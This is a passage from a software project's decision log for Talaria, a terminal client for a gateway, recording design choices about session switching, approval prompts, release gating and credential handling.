landing of a process). `focus_session` keeps its existing retain-everything behaviour.

**Rationale.** Three cases, three different right answers, and the middle one was the shipped
default for all three. Appending session B's seeded history onto session A's retained transcript is
the merged two-session view the project's non-goals forbid, with no marker saying where one
conversation ended. Blanking the pane on a reconnect to the *same* session destroys history the
operator can still see. And clearing on the first landing destroyed something subtler, caught by an
existing test: the transcript at that moment holds Talaria's own notes about *this launch* — the
compatibility check's blocking verdicts, "there is no previous session to resume" — so the one line
explaining a degraded startup vanished at the instant the session opened.

**Rejected alternative.** Putting the distinction inside `focus_session`. Its other caller reads it
as a reconnect, where retention is correct; splitting the meaning there would make one function
answer two questions. The distinction belongs to landing, which is the only operation that knows a
seed is about to follow.

**Revisit when.** A future multi-session view is wanted on purpose, at which point the non-goal
itself is what changes.

### A session carries two identities, and the state keeps both

**Decision.** `SessionState` gained `session_key` alongside `focused_session_id`. Landing reads the
runtime `session_id` from the reply for event correlation and the durable `session_key` (falling
back to `resumed`) for identity.

**Rationale.** A resume reply can carry different values for each
(`tui_gateway/methods_session.py:494-506`). Events are stamped with the runtime id, so that is what
the cross-session guard must compare against; the `session_key` is what survives the process, so it
is what the `/sessions` picker names a session by and what a later resume asks for. Reading the
durable id off `focused_session_id` points the switcher at an id the gateway forgets when the socket
closes.

**Revisit when.** The gateway stops returning both, or the picker needs a third identity (a title
that is stable across renames would be one).

### A session switch is refused while an answer is on the wire, rather than the answer being tracked across the switch

**Author.** unit U5 of
[the v0.2 plan](../plans/2026-08-08-talaria-v0-2-answerability-and-session-story-plan.md) (R8),
hardening `focus_session` before the `/sessions` switcher makes it reachable

**Decision.** `focus_session` refuses outright while `SessionState.answering` is non-empty, and
`switch_refusal` is the predicate a caller asks first so the refusal can be surfaced without a wire
call. The alternative considered — and written into the earlier queue note as "settle, don't drop" —
was to keep the in-flight prompt correlated across the switch so its outcome could still be applied
to the session it came from. It was rejected because Talaria's state holds exactly one session at a
time: `respond_live` applies the outcome to `self.state` when the call returns, so honouring a late
outcome across a switch would mean either a second per-session state to write it into, or
transcript writes aimed at a session the projection no longer serves. Refusing costs one RPC round
trip, and that window is bounded by the call timeout Talaria already sets.

The corollary is that `flushed_prompt_ids` is now retained across a switch (dropping the tombstone
set is what resurrects a closed prompt) and `approvals_seen` is no longer reset by a switch, so the
synthesized approval keys it numbers cannot repeat when the switcher returns to a session it has
already visited.

**Revisit when** Talaria holds more than one session's state at once. A merged multi-session view is
explicitly out of scope for v0.2, and it is the only shape in which tracking the answer across the
switch becomes cheaper than refusing.

### Declining a prompt is the reference client's own escape answer, sent down the ordinary answer path

**Author.** unit U2 of
[the v0.2 plan](../plans/2026-08-08-talaria-v0-2-answerability-and-session-story-plan.md)
(R3/R4, KTD4/KTD8)

**Decision.** `escape` on a focused prompt control declines the prompt, and what goes on the wire is
exactly what the gateway's own terminal client sends down its escape path: the empty field value for
clarify, sudo and secret, and the explicit `deny` choice for an approval. No new method, no protocol
change, and no second set of rules — a decline is sent, cleared, restored and latched by the existing
answer-outcome discipline, with only the transcript verb changing from "answered" to "declined".

An empty *approval* choice was rejected as the decline, and the asymmetry is the point: the gateway's
approval consumer blocks on `None` and on `"deny"` and returns approved for every other resolved
choice, so the value that refuses the other three bridges would authorize the command on this one.
The per-kind values live in one table (`DECLINE_VALUES`, `talaria/ui/prompts.py`) and the decline
message carries no value at all, so the widget layer has no way to post the wrong one.

Three narrower calls sit inside this one. `escape` in the composer stays unbound, so a double-press
can never be destructive. `escape` on an **unanswerable** card — two approvals queued, so neither can
be aimed at — does nothing: that card's decline is the `deny all` button its hint line names, and it
is the same call the interrupt sweep makes. And a confirmed `session.interrupt` (F4) sweeps per kind:
one `approval.respond {all: true, choice: "deny"}` for the approvals, each kind's empty answer for
clarify/sudo/secret, nothing for `terminal_read`. An interrupt whose outcome is unknown declines
nothing, for the same reason it does not apply the cancelled state — the turn may still be running,
and denying its approvals would refuse commands for live work.

**Revisit when** the gateway grows a decline method of its own, or when `approval.respond` gains a
discriminator — the second would make a per-approval decline aimable and remove the reason the
unanswerable card offers only a queue-wide one.

### `/sessions` is Talaria's own local command, and it shadows the gateway's dispatchable one of the same name (KTD6)

**Author.** unit U7 of
[the v0.2 plan](../plans/2026-08-08-talaria-v0-2-answerability-and-session-story-plan.md) (R7),
implementing the switcher

**Decision.** `/sessions` was added to `TALARIA_LOCAL_COMMANDS`
(`talaria/domain/commands.py`), and because the local set is resolved before the catalogue on every
lookup (`resolve_command`, PC6's rule), a typed `/sessions` now always opens Talaria's modal session
picker and never reaches the gateway. This is a genuine shadow, not a gap fill the way `/models` and
`/profiles` were when Talaria took those names: the registry already defines a real, dispatchable
`CommandDef("sessions", "Browse and resume previous sessions", "Session")`
(`hermes_cli/commands.py:180` at `7f4d15515`), under its own category, not one of the four `_TUI_EXTRA`
names `commands.py`'s module docstring discusses separately. From this unit onward that registry
command is unreachable from Talaria — `commands.catalog`'s own listing marks the entry
`talaria-local` rather than `dispatch`, the identical mechanism that already shadows a gateway's own
`/quit`.

**Rationale.** The name already says what the feature does, and a modal picker showing title, stored
id and recency, with the focused session marked, is strictly better for the switching task than the
gateway's own text listing. Taking the name is what makes `/sessions` discoverable without inventing a
second name an operator has to learn — the same argument that motivated the plural `/models`/`/profiles`
names not colliding with the gateway's singular `/model`/`/profile`, applied here to an actual
collision instead of an avoided one.

**Cost, stated plainly.** Whatever the gateway's own `/sessions` command shows becomes unreachable
from Talaria. Nothing in Hermes changes; an operator who wants the gateway's own listing has to reach
it from a different client.

**Revisit when.** The gateway's own `/sessions` listing gains information the picker does not show —
at that point the shadow is costing more than the modal is worth, and the fix is either to surface
that information in the picker or to stop shadowing the name.

### An approval-kind outcome that comes back "gateway not waiting" or a definite not_sent never restores; it settles and latches

**Decision.** `approval.respond` carries no request id (R9) — a single deny pops whatever sits at the
session queue's FIFO head, and `all: true` clears the whole queue — so no client-side scheme can aim a
wire call at one specific approval. Every place `talaria/ui/app.py` reads an outcome for an approval
prompt now treats a genuine `not_sent` (the call itself never reached a socket) the same way it already
treated a confirmed "nothing waiting" reply (`{"resolved": 0}`, `disposition == "discarded"`): the
prompt settles and latches, never restores. This applies uniformly across the three sites that can
receive an approval-kind `AnswerVerdict`: the ordinary single-answer path (`_record_prompt_outcome`),
the deny-all's own reply (`deny_all_approvals_live`'s `scope.taken` loop), and the deny-all's per-id
follow-up deny (`_deny_one_approval_followup`). Non-approval kinds (clarify, sudo, secret) are
unaffected — they carry real request ids on the wire, so their existing restore-on-`not_sent`
discipline stays aimed and correct.

**Rationale.** Every earlier attempt at this problem (the seq boundary, the resolved-count bound, the
per-id follow-up deny) redesigned the mechanism that decides which candidate a reply covers, and each
one only relocated the same underlying race one layer down, because the wire itself gives no id to
correlate against. Restoring on ambiguity is the dangerous direction: a card the gateway has actually
already resolved, restored to screen, sends every later answer attempt back through the same ambiguous
reply shape, restoring it again — an unkillable zombie that never clears itself. Settling and latching
is safe even when it is wrong about one specific card, because it self-heals through a channel outside
Talaria's own bookkeeping: if the gateway genuinely still holds that approval, its own unannounced
approval timeout (`tools/approval.py`) unblocks the waiting agent thread regardless of what Talaria's
screen shows, and the gateway fails closed on that timeout — which is itself the denial the operator's
deny-all or single decline asked for. The two failure directions are not symmetric: a restored zombie
compounds (it re-restores on every subsequent answer attempt), while an over-eager latch costs at most
one wasted keypress and self-corrects through the gateway's own timeout.

**Accepted residual.** An unaimed follow-up deny meant for one candidate can pop a different, genuinely
later approval off the gateway's FIFO queue instead. That later approval's own card is untouched by
Talaria's bookkeeping (correctly — Talaria has no way to know this happened) and stays on screen until
the operator's own next interaction with it, at which point the gateway's "nothing waiting" reply
settles and latches it through the same discarded-outcome path any approval takes when the gateway
resolves it out from under Talaria. One wasted keypress, no permanent zombie.

**Rejected alternative.** Continuing to redesign the correlation mechanism — another attempt at
guessing which candidate a reply's count or timing actually covers. Rejected because the wire gives no
id to correlate against under any scheme; every guess is provably subject to the same class of race
earlier attempts hit, just moved to a different boundary condition.

**Revisit when.** The gateway wire gains per-approval request ids, at which point every one of these
sites can correlate a reply to the specific approval it answers, and this whole policy collapses back
to ordinary aimed restore-on-`not_sent`.

## 2026-08-08

### v0.2's scope is chosen, and the four operability forks are settled by the operator

**Author.** the operator, choosing from the option space in the
[v0.2 handoff](../plans/2026-08-08-v0-2-session-handoff.md); planned in
[the v0.2 plan](../plans/2026-08-08-talaria-v0-2-answerability-and-session-story-plan.md)

**Decision.** v0.2 takes candidates A (make the interface answerable) and B (make `--resume` render
the conversation) plus the session switcher from the v0.1 brainstorm's deferred list and the
`absent_capability` misdiagnosis fix. Candidate C — block-level markdown — is *in the release scope*
but not in this plan: it is a requirement change with an open bounded-rendering question and gets
its own `/brainstorm` and an ADR first, honouring the operator's own recorded sequencing (defects
before markdown). Candidate D (the evidence-gap spine) is not taken; acceptance runs ride under a
real emulator where cheap.

Four interface forks were put to the operator on 2026-08-08 and settled:

- **Blocking prompts become reachable by a jump key with card hint lines and focus styling** —
  not a modal answering flow (prompts arrive mid-typing; a keyboard-owning modal steals the
  composer at the worst moment) and not focus-steal on mount (the `focus_new` guard exists
  deliberately). Revisit if the jump key proves insufficient live — the modal is the recorded
  second choice.
- **A confirmed F4 interrupt declines outstanding prompts.** The turn they belong to is dead;
  releasing the gateway's blocking wait beats letting it expire. A lost interrupt outcome still
  changes nothing.
- **The caret marker lives in the status region** — zero layout risk by construction. The
  composer-border alternative costs two permanent rows; revisit only if the marker proves too far
  from where the operator looks.
- **`/sessions` shadows the gateway's dispatchable command of the same name.** The name matches the
  intent and the modal picker beats the text listing. Revisit if the gateway's `/sessions` output
  gains information the picker does not show.

**Revisit when** any single fork's falsifier fires (each is named above and in the plan's KTDs) —
the scope itself is settled for v0.2.

### The `talaria` name on the Python Package Index is not asked for yet, because the project cannot yet promise it will keep it

**Author.** the operator, on reading the S5 research

**Decision.** Step S5 of the release plan stops after the research. The letter to the current owner is **not sent**, no PEP 541 request is filed, and `docs/plans/2026-08-08-pypi-name-request.md` moves to `status: deferred` with both drafts kept intact. Talaria continues to install from a git tag, and its user-facing documents continue to say — accurately — that it is deliberately not on the index.

**Why waiting is the stronger move, not merely the cheaper one.** The finding that reshaped S5 was that the project holding the name is abandoned but its author is not: an active maintainer with 128 public repositories and activity dated 2026-06-05. That makes the request a favour asked of a person rather than a form filed against a dead account, and a favour is spent once. Talaria is one release old and may not carry this name at v0.3 — a rename after a transfer would waste the ask entirely, and there is no version of this worth doing twice.

**Why nothing is lost by waiting.** The name's last upload was 2010-06-19. Sixteen years of dormancy does not become less dormant, so the case does not decay. The install path does not depend on the outcome. And the request itself gets stronger with time: a project with a settled name and a release history behind it is a more credible claimant than one with a working title.

**Why this is not the same as the "do not publish" decision.** Those are separate and both hold. Holding a name is not publishing under it, and publishing is blocked on the v0.1 verdict's own limits — nobody has driven the interface on Linux, no run has used a real terminal emulator — which are exactly the claims a package index would make on Talaria's behalf. Deferring the name request does not weaken that; it removes the only step that could have looked like preparation to publish.

**Revisit when both hold:** the name is settled, with no rename under consideration, *and* there is an actual intent to publish. Either one alone is not the trigger. Reopen at the letter, not at the PEP 541 form.

## 2026-08-07

### The release gate is overridable, and the override is a visible act rather than a private one

**Author.** the v0.1.0 release preparation, working the pre-mortem in the release plan before writing the workflow

**Decision.** `.github/workflows/release.yml` refuses to publish a tag unless the `v0-1-daily-driver` gate reads `READY`. The refusal is **absolute on the normal path** — a pushed `v*` tag — and **overridable on the manual path**: a `workflow_dispatch` run may set `allow_red_gate`, but only together with a typed `reason`, and both land in the run record along with the identity of whoever dispatched it. A gate that cannot be read at all is **not** overridable, and exits differently from a gate that reads red.

**Why an override exists at all.** A gate check that blocks releases while the verdict is red has an obvious failure mode: a defect drops the verdict, and the check then blocks the very patch that repairs it. That is a safety interlock jamming hardest exactly when it most needs to move, and the predictable human response — disabling the check under time pressure, at speed, with no record — is worse than the risk it was guarding. Building the escape hatch deliberately means the bypass is bounded, attributed and explained, rather than improvised.

**Why the reason is mandatory.** An override with no reason produces a run that says a rule was skipped and nothing about why, which is indistinguishable in six months from a mistake. Requiring the sentence costs the person bypassing the gate ten seconds and gives the next reader the whole story.

**Why "cannot read the gate" is not overridable.** The two failures call for opposite responses. A red gate means fix the software; an unreadable gate means the gating document moved, was renamed, or lost its `id`, and the check has quietly stopped checking anything. Allowing the override to cover both would let a check that verifies nothing be waved through as though it had merely disagreed. `scripts/gate_verdict.py` exits `1` for "read it, wrong verdict" and `2` for "could not determine", and the workflow treats them differently.

**The parser has one home.** Reading the fenced `gate` block inline in a workflow step would have produced a second implementation of what `tests/docs/test_gating_documents.py` already parses, free to drift while both kept passing. `scripts/gate_verdict.py` holds it, and the test suite runs that script *as a subprocess* — the interface continuous integration actually uses — asserting it reports the same verdict the suite parses, that it exits 1 on a mismatch, and that an unknown gate id exits 2. Gates are found by `id` rather than by path, so moving the document fails loudly instead of silently disabling the check.

#### Rejected alternatives

**No gate check.** Rejected because it makes the tag mean only that somebody typed `git tag`. The gating document exists to be consulted.

**An absolute check with no override.** Rejected on the pre-mortem above.

**Override by a repository variable or a commit-message token.** Rejected: both are settable well ahead of time and out of sight of the run, so neither carries attribution to the moment of the decision the way a dispatch input does.

### The TypeScript tree is not superseded bootstrap awaiting deletion — it is the reference recorder, and it stays

**Author.** the v0.1.0 release preparation, which set out to delete `src/` as routine cleanup and stopped when it read the import graph

**Decision.** Five files are removed from `src/`: `app.tsx`, `app.test.ts`, `cli.tsx`, `record/command.ts` and `transport/attach.ts`. Three stay: `record/recorder.ts`, `record/redact.ts` and `record/redact.test.ts`. `ink`, `react` and `@types/react` leave `package.json`, which becomes `private` and loses the `version`, `bin` and `files` keys that declared a publishable npm command named `talaria` pointing at a file that no longer builds. `CLAUDE.md`, `AGENTS.md` and `README.md` stop describing the tree as bootstrap awaiting removal and start describing what it is.

**Why the deletion was nearly wrong.** `CLAUDE.md` said the tree was "superseded bootstrap code", `AGENTS.md` said "the rest is discarded", and ADR-0004 had moved the project to Python. Every instruction in the repository pointed at removing it. Reading the imports first is what caught the problem: `tests/recorder/test_equivalence.py` runs `tests/recorder/ts_bridge/run_ts_recorder.mjs` in a `tsx` subprocess, that bridge imports `src/record/recorder.js`, and `recorder.ts` imports `redact.ts`. Those two files are the reference implementation the Python recorder is asserted *equivalent to* across the credential redaction boundary — the blocking bridges, `model.save_key`, nested and array credentials, camelCase keys, unparseable payloads. Deleting `src/` wholesale would have removed a credential-redaction guarantee while looking exactly like tidying, and it would have been reported as tidying.

**The tell was in the test file.** `test_equivalence.py` carries a docstring recording that this harness once skipped invisibly in continuous integration, and a guard — `TALARIA_REQUIRE_TS_BRIDGE=1` on the leg that fails the run — added specifically so it could not happen again. A test that has already been silently disabled once is a test worth checking the dependencies of before touching its inputs.

**Verified rather than assumed.** The equivalence suite passes with the bridge enforced after the cut: `TALARIA_REQUIRE_TS_BRIDGE=1 uv run pytest tests/recorder/` reports 122 passed, 17 of them in `test_equivalence.py`. `npm run check` passes with 43 redaction tests. `npm audit` reports zero vulnerabilities where it previously reported one high severity in a transitive development dependency, resolved incidentally by the lockfile regeneration.

#### Rejected alternatives

**Delete `src/` entirely, as the instruction files said to.** Rejected on the import graph. It would have traded a continuously-checked equivalence proof for a tidier directory listing, and the trade would have been invisible in the diff.

**Keep all eight files and change nothing.** Rejected because the dead five actively misled: `package.json` declared `bin: {"talaria": "dist/cli.js"}`, so the repository claimed to ship a Node command with the same name as the Python one, and three instruction files told every reader the whole tree was awaiting removal.

**Port the reference recorder to Python and delete the tree.** Rejected on what an oracle is for. An equivalence test against a reimplementation in the same language, by the same author, at the same time, proves that two expressions of one belief agree. The value here is that the TypeScript was written first, independently, and is now frozen.

**Revisit when.** The redaction contract is expressed as a specification that both implementations are checked against independently, rather than one being checked against the other. At that point the oracle has been replaced rather than deleted, and this entry's constraint is satisfied.

### Row 13 grades Talaria, not the machine Talaria runs on — and that clears the last condition on the v0.1 gate

**Author.** the operator, answering the scoping question the entry below this one left open, in the words "I don't think we should be grading the machine it runs on... we are grading Talaria"

**Decision.** Row 13 of the v0.1 daily-driver verdict is re-titled from "**R1** — the environment carries no credential" to "**R1** — Talaria places no credential in its environment", and graded `met`. One observation is scoped out of it: a credential the operator's shell exported *before* Talaria started, which is inherited and stays readable for the life of the process. The fact is not deleted, disputed or softened — it is named in the row, kept in `§R1 in full`, and still asserted by a test. What changes is that this row stops counting it as a gap.

**Consequence, stated up front because it is larger than the row.** Row 13 was the last condition on the `v0-1-daily-driver` gate — rows 19 and 6 both cleared earlier the same day. Under AE7 and R39 any single gap blocks the ready verdict, so with no gap left the verdict moves from **NOT READY** to **READY**, for the first time since the document was written on 2026-08-02. That was surfaced before the decision was taken rather than discovered after it.

#### Why

Every other row of that evidence table grades Talaria: what it sends, what it writes, what it leaves behind, what it restores. Row 13 alone graded a variable that Hermes publishes and the operator's shell exports, inside a process Talaria did not create and cannot alter. Talaria's own contribution to its environment is measured and empty, and since earlier the same day no route it supports adds to it at all.

Grading Talaria for the contents of the environment block it is handed is a category error rather than a finding, and the practical effect of leaving it in place was a permanently red row: no code change reaches the value, so the row could never move, and a gate held shut by a condition nobody can satisfy stops carrying information.

#### What was ruled out first, because it is the obvious answer and it is wrong

Scrubbing `os.environ` and re-execing. It does hand the child a clean snapshot, and it buys nothing: the reader who can see Talaria's environment block is the same user who can see the launching shell's, where the exported value still is. That moves the value one hop further away rather than removing it. Recording the wrong mechanism would have made this exclusion unfalsifiable, so the right one is written into the verdict document.

#### The falsifier, which is stronger than the precedent's

`terminal.read.respond` was scoped out of row 6 on 2026-08-07 with a falsifier that needs a person to run an experiment against a gateway configured a particular way. This one needs nobody: four tests that already exist and already pass go red if Talaria ever becomes a route by which a credential reaches an environment.

| If this changes | This test fails |
| --- | --- |
| a member of `CredentialSource` names an environment variable | `test_no_credential_source_names_an_environment_variable` |
| `LoopbackTokenProvider` regains a constructor parameter through which one could be supplied | `test_the_provider_has_no_environment_injection_point` |
| a configured endpoint is read for a credential rather than refused | `test_a_configured_endpoint_carrying_a_credential_is_refused` |
| a running Talaria's environment carries a credential name it was not launched with | `test_talaria_adds_no_credential_of_its_own_to_its_environment` |

**Revisit when** any of those four goes red, or when Hermes changes how it publishes a session token such that an operator has a reason to export one again.

#### Not supported, and this is unchanged from the entry below

**That R1's environment clause is now met, technically or otherwise.** It is not. R1 asks that a running Talaria's command line *and* environment carry no credential, and an operator who exports one still defeats the second half on both platforms. Row 13 being `met` and R1's environment clause being unmet are consistent statements only because the row's subject is narrower than the requirement's, which is exactly why the row was re-titled in the same edit — the old title claimed the requirement, and the new grade only supports the narrower claim.

`test_the_inherited_credential_is_visible_in_the_process_environment` is untouched and still asserts the failure, so a future Talaria that does scrub its inherited environment turns it red and somebody has to delete it on purpose. `QUEUED.md`'s standing prohibition against widening R1's wording so the argv half satisfies it still stands, and this decision does not widen it: R1's wording is unchanged, and it is the row that narrowed.

#### Rejected alternatives

**Leave row 13 blocking.** Defensible, and it was the status quo for five days. Rejected because the condition is unsatisfiable by anything in this repository, so the row would hold the gate shut permanently while telling a reader nothing about Talaria. A verdict that can never move is not a verdict.

**Keep the verdict at NOT READY by adding a new blocking row for the human-use gap** — no person has driven the interface on Linux, and no run on either platform has used a real terminal emulator rather than a bare pseudo-terminal. Both are true and both are recorded. Rejected because no requirement in this gate's declared coverage (R1, R2, R3, R34, R36, R39, AE7, AE10, F1, F7) asks for either, so promoting them to blocking rows after the fact would be moving the goalposts to keep a preferred answer — the mirror image of the dishonest clearing this document has twice been burned by. They are recorded instead under the verdict as explicit limits on what READY covers, where a reader deciding whether to use Talaria will actually meet them.

**Grade the row `met` without re-titling it.** Rejected: the row would then assert "the environment carries no credential" while the document elsewhere says an exported credential is still visible in it. The re-title is what keeps the grade and the prose from contradicting each other.

#### A hole in the gate contract, found by mutating this change and closed in it

Clearing the last condition exposed a gap in `tests/docs/test_gating_documents.py`. Every condition check in that module loops over the gate block's **declared** conditions, so all of them go vacuous for a gate that declares none — which is exactly what a gate looks like once it clears. Mutating the verdict document to put row 13 back to `partially unmet` while leaving the block with no `blocks-on` line left nine tests green on a gate claiming READY over an unmet row.

`test_every_uncleared_row_declares_itself_as_a_condition` closes it by reading the other way, from the table towards the block: any row whose grade is not `met` or `measured` must appear as a declared condition. The grade is matched by **exact membership on the status cell's first word**, never by containment, because `"met" in "partially unmet"` is true — the same prefix-negation trap that let this module's verdict check pass `READY` against a document reading `NOT READY`, recorded in `LEARNINGS.md` on 2026-08-06.

**Worth noting where this was found.** Not by review, and not by the suite, which was green. By deliberately mutating the document in the direction the checks did not read, as a falsifiability control on a change that had every reason to be scrutinised. A gate contract that has only ever been exercised against a blocking gate has never been exercised against the state it exists to certify.

### The endpoint URL stops being a credential source, and the decision that kept it is reopened because both its premises measured false

**Author.** the row-13 residual pass, which set out to report what removing the route would cost and found the cost had already been paid

**Decision.** A `token` query parameter on `TALARIA_GATEWAY_URL` is no longer a credential source. `resolve_endpoint` **refuses** a configured endpoint carrying a credential rather than stripping it, `LoopbackTokenProvider` loses its `environ` injection point entirely, and `"endpoint-url"` leaves `CredentialSource`. Two routes remain: a `token` key in `<config_dir>/credentials` at mode `0600` or stricter, and the interactive hidden prompt. The refusal covers all three shapes `url_carries_credential` names — query parameter, userinfo, and fragment — for every configured source, which is the environment variable, the credential file's `url` key, and the `talaria record` endpoint argument.

This makes one sentence true that was false the day before: **no route Talaria supports places a credential in its environment, its command line, or shell history.**

#### Why the entry above this one, from 2026-08-06, said not to do this

That entry — "`HERMES_DASHBOARD_SESSION_TOKEN` leaves the credential chain, and row 13 may be re-graded exactly one step — not to *met*" — carries a rejected alternative reading "remove route 1 as well, so no environment-borne route survives", rejected as out of scope on two stated premises. **Both were measured on 2026-08-07 and neither holds.**

**Premise one: "`talaria record`'s design leans on `TALARIA_GATEWAY_URL` resolving both halves."** Measured false. Under `env -i` with only `HOME`, `PATH` and `TERM` set, `talaria record` authenticated against a live Hermes on `127.0.0.1:9119` and recorded a `gateway.ready` frame using nothing but the `0600` credential file. `resolve_endpoint` has read a `url` key from that same file since before the decision was written, so the file supplies both halves on its own. The premise described a convenience as a dependency.

**Premise two, which appears as the entry's "Revisit when": "Hermes gains an HTTP or file-based way to hand a client its session token directly."** Already satisfied when it was written, by two days. `talaria refresh-credential` (`talaria/transport/refresh.py`, shipped 2026-08-04) fetches the dashboard index over HTTP — unauthenticated, the same request the dashboard's own web UI makes on every load — and reads the injected session token out of the page. The condition named a capability that already existed and was already in use by this repository.

**This is the failure mode worth naming, more than the route removal itself.** A "revisit when" condition is only as good as the check that it is not already true. Neither premise was wrong when reasoned about; both were wrong when measured, and nothing in the intervening day changed the code — only the checking. A deferral rests on a claim about the world, and a claim about the world is a thing to measure before writing "out of scope" next to it.

#### Refused, not stripped — and the reason is the same one `talaria record` was built on

Stripping was the tempting shape: the credential is dropped, the operator's configuration keeps working, nothing breaks. That is precisely the objection. The operator would go on exporting a credential that is readable to anyone who can read their process and is in their shell history, learning nothing, while it silently stopped being the thing that authenticated them. `talaria record` has refused the identical string on argv since 2026-08-05 for the identical reason (`LEARNINGS.md`: "stripping preserves the exact habit that leaked it"), and the two were only ever different in which place the operator had put the value.

The refusal names the source, names `talaria refresh-credential` as the route that works, and reproduces nothing — not the value, not the URL that carried it. It tells the operator to rotate **only** when the source was the environment or argv; a `0600` credential file is not an exposure, and telling its owner to rotate would be false.

#### How far this lets row 13 be re-graded — still not to *met*

Row 13 loses one of its two residuals. The other is unchanged and is not Talaria's to fix: an inherited `HERMES_DASHBOARD_SESSION_TOKEN` stays readable from `/proc/<pid>/environ` and `ps -E` for the life of the process. Scrubbing cannot fix it — the kernel snapshots the block at `exec` — and re-execing narrows nothing, because the same-user reader who can read Talaria's environment can equally read the shell's that launched it. `tests/transport/test_process_surface.py::test_the_inherited_credential_is_visible_in_the_process_environment` still asserts that failure, unchanged, and `QUEUED.md`'s standing prohibition against widening R1's wording still stands.

**Whether row 13 can now reach *met* is a scoping decision about what the row grades, and it has not been made here.** Every other row in that table grades Talaria; row 13 currently grades a variable Hermes publishes and the operator's shell exports. Re-scoping it the way `terminal.read.respond` was re-scoped out of row 6 — with a named, falsifiable condition — is available and is the operator's call. Until then the gate keeps blocking on row 13.

**Cost, stated plainly.** An operator using the removed route runs `talaria refresh-credential` once and unsets the credential from their exported endpoint; if their endpoint is not the default, they add a `url` key to the same file. Eleven test modules changed. One rotation test was deleted rather than re-expressed — `test_a_rotated_token_on_the_endpoint_url_is_picked_up_too` existed to show KTD11's per-dial rule covered *both* rotating levels, and there is now one — with a comment left at its site, because a rotation test vanishing in the same commit as a credential route is exactly the shape of a guarantee dropped by accident.

**Rejected alternative — strip silently and log a warning.** A warning in a full-screen terminal interface is a line that scrolls past during startup. The operator most likely to be affected is the one least likely to be watching, since the whole point of an exported credential is unattended launch.

**Rejected alternative — refuse the query parameter only, and keep dropping userinfo and fragments quietly.** Only the query parameter can actually authenticate against Hermes, so this is the narrowest rule that closes the working leak. It also builds the trap: an operator refused for `?token=` moves the value into `#token=` and is sent away happy with the credential still in their environment. The shared predicate refuses all three.

**Revisit when.** A gated (non-loopback) deployment arrives and `GatedTicketProvider` rewrites the chain wholesale; or an operator reports a launch context where no file can be written and no terminal exists, which is the one shape neither surviving route covers.

### Row 6 is graded on matched replies, and a pin the measurement proves wrong gets corrected rather than defended

**Author.** the reply-side pass that closed row 6, which found two of the shapes it was checking against were wrong

**Decision.** Row 6 of the v0.1 gate is graded `measured` on a two-part standard,
both parts stated so neither can be quietly relaxed. Every evidence-only method
in scope must have (1) at least one live outbound call in the recording corpus,
and (2) that call's reply matched back to it on JSON-RPC `id` and compared
against the pinned `response_shape` using `talaria.domain.compat.compare_shape`
— the production comparison, not a re-implementation of it. Enumeration alone is
not enough for the grade.

**Why the second part exists.** Enumeration answers "did Talaria call it". The
row asks whether these methods are compatible. Those are different questions, and
on 2026-08-07 they gave different answers: all twelve in-scope methods had live
calls, and two of the twelve had replies that did not match the pin. A row graded
on enumeration alone would have cleared clean and been wrong about two methods.

**And when the measurement contradicts the pin, the pin loses.** The baseline is
a record of what Hermes returns, so a measurement that finds it wrong and
corrects it on source evidence is the row working, not the row being dodged. Two
guards keep that from becoming a licence to edit whatever fails: the correction
must be confirmed against the Hermes source independently of the reply that
prompted it, and every corrected shape is pinned in
`tests/domain/test_recorded_reply_shapes.py` so a revert fails. Both corrections
of 2026-08-07 carry a source line — `approval.respond`'s `resolved` is typed
`-> int` in `tools/approval.py:2490-2505`, and `session.resume`'s
`messages_omitted` is set on all three of its success paths.

**Rejected: grade the row on enumeration and treat reply shapes as rows 17/18's
job.** Those rows do reply-matching only for the methods they cover — startup
acceptance and one streamed turn — which is five of eighteen. Nothing would have
covered the bridges, and the two wrong pins would still be in the file.

**Rejected: report the drift and leave row 6 blocking on it.** Defensible on its
face and wrong on inspection: the drift was in Talaria's record of Hermes, not in
Talaria's behaviour, and `talaria/ui/app.py` was already reading `resolved` as
the count it is. Blocking a gate on a stale comment while the code is correct
grades the documentation, not the client.

**What this does not do.** It does not prove nested compatibility.
`compare_shape` is top-level only (row 6a), by an explicit v0.1 scope decision,
and one matched reply per method is not exhaustive traffic. The row is graded on
the standard it declares.

**Revisit when.** `compare_shape` gains nested comparison, or a third pinned
shape turns out to be wrong — two corrections found by the first reply-side pass
ever run is a rate worth re-reading if it continues.

### `terminal.read.respond` leaves row 6's runtime-evidence requirement, and the exclusion names its own falsifier

**Author.** the operator, after the F2–F6 live-evidence run left row 6 one method short on something no amount of driving Talaria could produce

**Decision.** Row 6 of the v0.1 gate no longer requires runtime evidence for
`terminal.read.respond`. The method stays in `talaria/domain/compat.py` and stays
required for compatibility; nothing about what Talaria must support changed. What
changed is that the gate stops counting its absence as a gap.

**The condition, which is the whole justification.** Talaria answers this bridge
without a human overlay — `UNATTENDED_KINDS` is exactly `{"terminal_read"}` — so
the client half exists and would run. The request never arrives because the
gateway only emits `terminal.read.request` when the agent calls the
`read_terminal` tool, and that tool is offered to the model only when
`check_read_terminal_requirements()` passes, which tests the **gateway process's**
`HERMES_DESKTOP` environment variable. Its own docstring: "Desktop GUI only —
HERMES_DESKTOP is set on the gateway the app spawns." ADR-0001 makes Talaria a
client that dials a gateway it did not launch, so whether that variable is set is
not Talaria's to arrange.

**What was ruled out first, because it was the obvious answer and it was wrong.**
The tool returns "read_terminal is only available in the Hermes desktop app" when
its platform callback is absent, so an absent callback looks like the
explanation. It is not: `tui_gateway/server.py` wires `read_terminal_callback`
for every session and it reaches the tool through `run_agent.py` →
`agent_init.py` → `tool_executor.py`. The session that could not call the tool
had a callback. Recording the wrong mechanism would have made this exclusion
unfalsifiable, because nobody would have known what to test.

**The falsifier, stated so the exclusion can be undone.** Point Talaria at a
gateway whose process has `HERMES_DESKTOP` set, ask the agent to read the
terminal, and the bridge should complete. If it does, this decision is wrong and
the row goes back to requiring the evidence.

**Rejected: leave it required.** That is the status-quo option and it looks like
the rigorous one. It is not: it leaves a blocking row permanently short by a
method whose request is gated on an environment variable of a process Talaria
does not start, which converts a measurement into a stalemate. A gate condition
nobody can satisfy or refute stops carrying information.

**Rejected: drop it from `compat.py` as well.** Tempting for symmetry and wrong.
Talaria implements the bridge and a desktop-spawned gateway can send the request
at any time; a client that stopped pinning the shape would drift silently against
a method it still answers.

**What this does not do.** It does not clear row 6. `secret.respond` remains
outstanding and the row blocks on it, so the verdict stays **NOT READY** on rows
6 and 13.

**Followed later the same day.** `secret.respond` was provoked and answered live
a few hours after this entry was written, and row 6 cleared with
`terminal.read.respond` still excluded. The sequencing is left visible on
purpose: this decision did not clear the row, and reading it as though it had
would credit an exclusion with work a live run did.

